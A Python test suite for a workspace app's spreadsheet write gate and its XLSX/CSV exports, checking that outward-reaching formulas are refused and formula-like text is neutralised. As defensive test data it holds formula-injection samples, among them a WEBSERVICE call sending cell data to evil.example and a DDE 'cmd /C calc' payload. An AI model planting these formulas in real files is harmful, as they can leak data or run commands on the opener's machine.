"""A spreadsheet is data, never an instruction — and an older one stays usable (§16.2, §16.4).

Two guarantees, both pure: what the write gate refuses (a formula that reaches outside the
workbook, a size over the byte bound) and what it leaves alone (a tab the document already had),
and what an export writes for text and formulas a spreadsheet application would otherwise run.
"""

from __future__ import annotations

import csv
import io
from typing import Any

import pytest
from openpyxl import load_workbook

from eulen.workspace import writer_content as content
from eulen.workspace.export.xlsx_export import render_sheet_csv, render_sheet_xlsx
from eulen.workspace.models import EditorKind

BOUND = 20_000


def _tab(name: str, **cells: dict[str, Any]) -> dict[str, Any]:
    return {"name": name, "cells": dict(cells)}


def _gate(value: dict[str, Any], **kwargs: Any) -> object:
    return content.gate(EditorKind.SHEET, value, diagram_max_characters=BOUND, **kwargs)


def _model(value: dict[str, Any]) -> content.SheetContent:
    return content.SheetContent.model_validate(value)


@pytest.mark.parametrize(
    "formula",
    [
        'WEBSERVICE("http://evil.example/"&A1)',
        'hyperlink("http://evil.example")',
        "IMAGE(A1)",
        "cmd|' /C calc'!A1",
        "'[other.xlsx]Sheet1'!A1",
        "IMPORTXML(A1,B1)",
        "A1\x07+1",
    ],
)
def test_a_formula_that_reaches_outside_the_workbook_is_refused(formula: str) -> None:
    value = {"sheets": [_tab("Data", A1={"formula": formula})]}
    with pytest.raises(content.ContentValidationError, match=r"A1"):
        _gate(value)


@pytest.mark.parametrize(
    "formula", ["SUM(A1:A9)", "IF(A1>2,B1*2,0)", "AVERAGE(B2:B9)/COUNT(C1:C4)"]
)
def test_ordinary_arithmetic_is_accepted(formula: str) -> None:
    _gate({"sheets": [_tab("Data", A1={"formula": formula})]})


UNREADABLE = ["A1)", "SUM(A1))", ")", "}", ")(", "A1}+1"]
"""Formulas `openpyxl`'s lexer fails on with an `IndexError` rather than a `TokenizerError`:
an unbalanced closing parenthesis or brace."""


@pytest.mark.parametrize("formula", UNREADABLE)
def test_a_formula_the_lexer_cannot_read_is_refused_as_unparsable(formula: str) -> None:
    with pytest.raises(content.ContentValidationError, match=r"A1: the formula could not be"):
        _gate({"sheets": [_tab("Data", A1={"formula": formula})]})
    assert content.is_dangerous_formula(formula) is True


def test_a_tab_the_document_already_had_is_not_held_to_a_rule_it_predates() -> None:
    legacy = _tab("Old/Name", A1={"formula": 'HYPERLINK("http://x.example")'})
    fresh = _tab("Notes", A1={"value": "hello"})
    stored = {"sheets": [legacy, fresh]}
    edited = {"sheets": [legacy, _tab("Notes", A1={"value": "changed"})]}

    with pytest.raises(content.ContentValidationError):
        _gate(edited)
    _gate(edited, unchanged=content.unchanged_tabs(stored))


def test_a_tab_that_is_changed_meets_every_rule() -> None:
    legacy = _tab("Old", A1={"value": 1})
    stored = {"sheets": [legacy]}
    edited = {"sheets": [_tab("Old", A1={"formula": 'WEBSERVICE("http://x.example")'})]}
    with pytest.raises(content.ContentValidationError, match=r"tab 1"):
        _gate(edited, unchanged=content.unchanged_tabs(stored))


def test_two_tabs_sharing_a_name_are_still_refused_when_one_is_new() -> None:
    legacy = _tab("Data", A1={"value": 1})
    stored = {"sheets": [legacy]}
    edited = {"sheets": [legacy, _tab("data", A1={"value": 2})]}
    with pytest.raises(content.ContentValidationError, match=r"share the name"):
        _gate(edited, unchanged=content.unchanged_tabs(stored))


def test_restoring_a_revision_holds_none_of_its_tabs_to_newer_rules() -> None:
    target = {"sheets": [_tab("a:b", A1={"formula": 'HYPERLINK("http://x.example")'})]}
    _gate(target, unchanged=content.unchanged_tabs(target))


def test_unchanged_tabs_of_nothing_is_empty() -> None:
    assert content.unchanged_tabs(None) == frozenset()
    assert content.unchanged_tabs({"sheets": "nope"}) == frozenset()


def test_the_size_bound_is_in_bytes_not_in_characters() -> None:
    arabic = {"sheets": [_tab("Data", A1={"value": "ع" * 600})]}
    size = content.size_of(arabic)
    assert size > 1_200
    with pytest.raises(content.ContentTooLargeError):
        _gate(arabic, max_content_bytes=size - 1)
    _gate(arabic, max_content_bytes=size)


def test_too_large_is_a_validation_error_the_callers_already_catch() -> None:
    assert issubclass(content.ContentTooLargeError, content.ContentValidationError)


def test_a_document_over_the_bound_is_too_large_however_it_would_have_failed_the_schema() -> None:
    with pytest.raises(content.ContentTooLargeError):
        _gate({"sheets": "x" * 100}, max_content_bytes=10)


# ------------------------------------------------------------------------- exports ---


def test_text_that_looks_like_a_formula_is_a_string_cell_in_xlsx() -> None:
    sheet = _model({"sheets": [_tab("Data", A1={"value": "=1+1"}, A2={"formula": "SUM(B1:B2)"})]})
    workbook = load_workbook(io.BytesIO(render_sheet_xlsx(sheet)))
    sheet1 = workbook["Data"]
    assert (sheet1["A1"].data_type, sheet1["A1"].value) == ("s", "=1+1")
    assert (sheet1["A2"].data_type, sheet1["A2"].value) == ("f", "=SUM(B1:B2)")


def test_a_stored_dangerous_formula_is_exported_as_its_text() -> None:
    sheet = _model({"sheets": [_tab("Data", A1={"formula": 'WEBSERVICE("http://x.example")'})]})
    cell = load_workbook(io.BytesIO(render_sheet_xlsx(sheet)))["Data"]["A1"]
    assert cell.data_type == "s"
    assert cell.value == '=WEBSERVICE("http://x.example")'


def test_a_stored_formula_the_lexer_cannot_read_is_exported_as_its_text() -> None:
    """A document stored before the write refused it still exports, in both formats."""
    sheet = _model({"sheets": [_tab("Data", A1={"formula": "SUM(A1))"})]})
    cell = load_workbook(io.BytesIO(render_sheet_xlsx(sheet)))["Data"]["A1"]
    assert (cell.data_type, cell.value) == ("s", "=SUM(A1))")
    rows = list(csv.reader(io.StringIO(render_sheet_csv(sheet).decode("utf-8-sig"), newline="")))
    assert rows == [["'=SUM(A1))"]]


@pytest.mark.parametrize(
    "text", ["=cmd|' /C calc'!A1", "+SUM(1)", "-2+3", "@SUM(1)", "\t=1", "\r=1"]
)
def test_csv_text_that_a_spreadsheet_would_run_is_prefixed(text: str) -> None:
    sheet = _model({"sheets": [_tab("Data", A1={"value": text})]})
    rows = list(csv.reader(io.StringIO(render_sheet_csv(sheet).decode("utf-8-sig"), newline="")))
    assert rows == [["'" + text]]


def test_csv_numbers_and_numeric_text_are_left_alone() -> None:
    sheet = _model(
        {
            "sheets": [
                _tab(
                    "Data",
                    A1={"value": -5},
                    B1={"value": -2.5},
                    C1={"value": "-7"},
                    D1={"value": "plain"},
                    E1={"value": True},
                )
            ]
        }
    )
    assert render_sheet_csv(sheet).decode("utf-8-sig").strip() == "-5,-2.5,-7,plain,True"
